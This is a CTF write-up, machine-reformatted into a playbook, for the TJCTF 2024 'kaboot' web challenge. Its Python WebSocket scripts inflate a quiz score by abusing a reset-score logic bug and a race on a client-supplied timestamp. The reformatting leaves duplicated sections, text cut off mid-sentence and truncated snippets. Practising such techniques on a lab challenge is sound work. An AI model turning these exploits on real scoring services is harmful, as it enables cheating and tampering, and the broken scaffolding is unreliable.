# kaboot

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A81EBABEFB39947D`
> Repository: siunam321/CTF-Writeups
> Original path: TJCTF-2024/web/kaboot/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TJCTF-2024/web/kaboot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TJCTF 2024
**Difficulty:** 

## Description

36 solves / 186 points Author: kpdfgo Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Concept

36 solves / 186 points Author: kpdfgo Overall difficulty for me (From 1-10 stars): ★★★★★★★☆☆☆

## Objective

Reproduce the documented solution for kaboot and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Reset Score Logic Bug
- Race Condition in `send_time` Check

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Index page: In here, we can click the "Create" button to create a new Kaboot room: Burp Suite HTTP history: After clicking the "Create" button, it'll send a POST request to /create, and it'll redirect us to /room/: In this room endpoint, it uses WebSocket to communicate with the server: In the first 2 WebSocket messages, the server sends to us with the room's name and the question's information, such as question, answers. After creating a new room, we can submit one of those answers to answer th

```bash
┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|13:07:31(HKT)]
└> file server.zip
server.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|13:07:34(HKT)]
└> unzip server.zip
Archive:  server.zip
   creating: server/
  inflating: server/Dockerfile
   creating: server/static/
  inflating: server/static/script.js
  inflating: server/static/main.css
  inflating: server/static/room.css
  inflating: server/app.py
   creating: server/templates/
  inflating: server/templates/create.jinja
  inflating: server/templates/room.jinja
  inflating: server/kahoot.json
  inflating: server/flag.txt
```

**Expected:** {"id":"427c3b8f-89ab-9477-cd87-1da95160173b","answer":1,"send_time":1716181382.9278429}
...
{"name": "swiftie-core", "questions": [{"question": "what is the best taylor swift song?", "answers": ["cruel summer", "daylight (stosp's version)", "all too well (10 minute version)", "all too well (5 minute version)"], "answer": 1}, {"question": "can I ask you a question???", "answers": ["me-hee-hee", "what did you do???", "por supuesto", "did you ever have someone kiss you in a crowded room?"], "answer": 3}, {"question": "what was the last song I cried to?", "answers": ["all too well", "all too well", "all too well", "all too well"], "answer": 1}, {"question": "what is the better version?", "answers": ["both", "taylor's version", "the original", "neither"], "answer": 1}, {"question": "when did I last listen to taylor swift?", "answers": ["last month", "yesterday", "today", "last week"], "answer": 3}, {"question": "how was the eras tour?", "answers": ["idk I couldn't get tickets", "star-struck", "I slept through it", "a fever dream"], "answer": 3}, {"question": "what is the best tayl
...
[...]
from flask_sock import Sock
[...]
flag = open('flag.txt').read().strip()

with open('kahoot.json'

### enumeration: Enumeration (command 2)

Index page: In here, we can click the "Create" button to create a new Kaboot room: Burp Suite HTTP history: After clicking the "Create" button, it'll send a POST request to /create, and it'll redirect us to /room/: In this room endpoint, it uses WebSocket to communicate with the server: In the first 2 WebSocket messages, the server sends to us with the room's name and the question's information, such as question, answers. After creating a new room, we can submit one of those answers to answer th

```python
from time import time

def race():
    RACE_WINDOW = 0.00000055 # feel free to adjust this value
    send_time = time() + RACE_WINDOW
    recv_time = time()

    if send_time >= time():
        print('[-] We\'re sending too fast!')
        return

    new_score = 1000 + max((send_time - recv_time) * 50, -500)
    print(f'[+] New score: {new_score}')

if __name__ == '__main__':
    for _ in range(10):
        race()
```

**Expected:** {"id":"427c3b8f-89ab-9477-cd87-1da95160173b","answer":1,"send_time":1716181382.9278429}
...
{"name": "swiftie-core", "questions": [{"question": "what is the best taylor swift song?", "answers": ["cruel summer", "daylight (stosp's version)", "all too well (10 minute version)", "all too well (5 minute version)"], "answer": 1}, {"question": "can I ask you a question???", "answers": ["me-hee-hee", "what did you do???", "por supuesto", "did you ever have someone kiss you in a crowded room?"], "answer": 3}, {"question": "what was the last song I cried to?", "answers": ["all too well", "all too well", "all too well", "all too well"], "answer": 1}, {"question": "what is the better version?", "answers": ["both", "taylor's version", "the original", "neither"], "answer": 1}, {"question": "when did I last listen to taylor swift?", "answers": ["last month", "yesterday", "today", "last week"], "answer": 3}, {"question": "how was the eras tour?", "answers": ["idk I couldn't get tickets", "star-struck", "I slept through it", "a fever dream"], "answer": 3}, {"question": "what is the best tayl
...
[...]
from flask_sock import Sock
[...]
flag = open('flag.txt').read().strip()

with open('kahoot.json'

### analysis: Reset Score Logic Bug

Armed with above information, we can abuse the reset score logic bug to gain more than 9999 score! To do so, I'll write a Python solve script: Nice! We successfully exploited the reset score logic bug to gain more than 9999 score! Flag: <REDACTED_FLAG>

```python
import websockets
import asyncio
import json
import base64
import time
import re

async def exploit(url):
    QUESTION_LENGTH = 10
    LOCAL_FLAG_FORMAT = r'(flag\{[ -z|~]+\})'
    FLAG_FORMAT = r'(tjctf\{[ -z|~]+\})'
    try:
        async with websockets.connect(url) as websocket:
            message = await websocket.recv() # room's title name message

            for i in range(QUESTION_LENGTH):
                message = await websocket.recv() # question and answer information message
                question = json.loads(base64.b64decode(message).decode())
                answer = question['answer']

                id = '1' if i == 0 else '2'
                sendTime = time.time()
                encodedMessage = base64.b64encode('{{"id":"{0}","answer":{1},"send_time":{2}}}'.format(id, answer, sendTime).encode())
                await websocket.send(encodedMessage)

            message = await websocket.recv() # final answer's information
            finalMessage = json.loads(base64.b64decode(message).decode())
            if 'omg congrats' not in finalMessage['message']:
                print('[-] Current score is = 10000. Here\'s the flag: {flag}')
    except websockets.exceptions.ConnectionClosedError:
        print('[*] Connection closed')

if __name__ == "__main__":
    # url = "ws://localhost:5000/room/literally_anything" # local testing
    url = "wss://kaboot-0af29d2ec5fe4b03.tjc.tf/room/literally_anything" # remote instance

    ATTEMPT = 2 # run twice to gain score >= 10000
    for i in range(ATTEMPT):
        print(f'[*] Attempt {i + 1}...')
        asyncio.run(exploit(url))
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/TJCTF-2024/web/kaboot)-[2024.05.20|15:09:46(HKT)]
└> python3 solve_logic_bug.py
[*] Attempt 1...
[-] Current score is = 10000. Here's the flag: <REDACTED_FLAG>

### analysis: Race Condition in `send_time` Check

We can also exploit the race condition in the client's send_time condition via this Python solve script: However, this takes a lot of attempts to gain more than 9999 score.

```python
import websockets
import asyncio
import json
import base64
import time
import re

allScores = list()

async def exploit(url, raceWindow):
    QUESTION_LENGTH = 10
    LOCAL_FLAG_FORMAT = r'(flag\{[ -z|~]+\})'
    FLAG_FORMAT = r'(tjctf\{[ -z|~]+\})'
    try:
        async with websockets.connect(url) as websocket:
            message = await websocket.recv() # room's title name message

            for i in range(QUESTION_LENGTH):
                message = await websocket.recv() # question and answer information message
                question = json.loads(base64.b64decode(message).decode())
                if i != 0:
                    LastKnownScore = question['scores'][-1][2]
                    print(f'[*] Last known score: {LastKnownScore}')
                if 'message' in question and question['message'] == '???':
                    print('[-] You\'re sending too fast! Adjust the race window to a *lower* value!')
                    return

                answer = question['answer']
                ID = '1'
                sendTime = time.time() + raceWindow

                encodedMessage = base64.b64encode('{{"id":"{0}","answer":{1},"send_time":{2}}}'.format(ID, answer, sendTime).encode())
                await websocket.send(encodedMessage)

            message = await websocket.recv() # final answer's information
            finalMessage = json.loads(base64.b64decode(message).decode())
            finalScore = finalMessage['scores'][-1][2]
            print(f'[*] Final score: {finalScore}')
            allScores.append(finalScore)
            
            if finalMessage['message'] == '???':
                print('[-] You\'re sending too fast! Adjust the race window to a *lower* value!')
            elif finalMessage['message'] == 'sucks to suck brooooooooo':
                print('[-] Current score is = 10000. Here\'s the flag: {flag}')
                    exit(0)
    except websockets.exceptions.ConnectionClosedError:
        print('[*] Connection closed')

if __name__ == "__main__":
    # url = "ws://localhost:5000/room/literally_anything" # local testing
    url = "wss://kaboot-e29d3ec9287c0db8.tjc.tf/room/literally_anything" # remote instance

    raceWindow = 0.10555555 # adjust this race window value
    ATTEMPT = 100
    for i in range(ATTEMPT):
        print(f'[*] Attempt {i + 1}...')
        asyncio.run(exploit(url, raceWindow))
    
    highestScore = max(allScores)
    print(f'[*] Highest score: {highestScore}')
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TJCTF-2024/web/kaboot/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TJCTF-2024/web/kaboot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
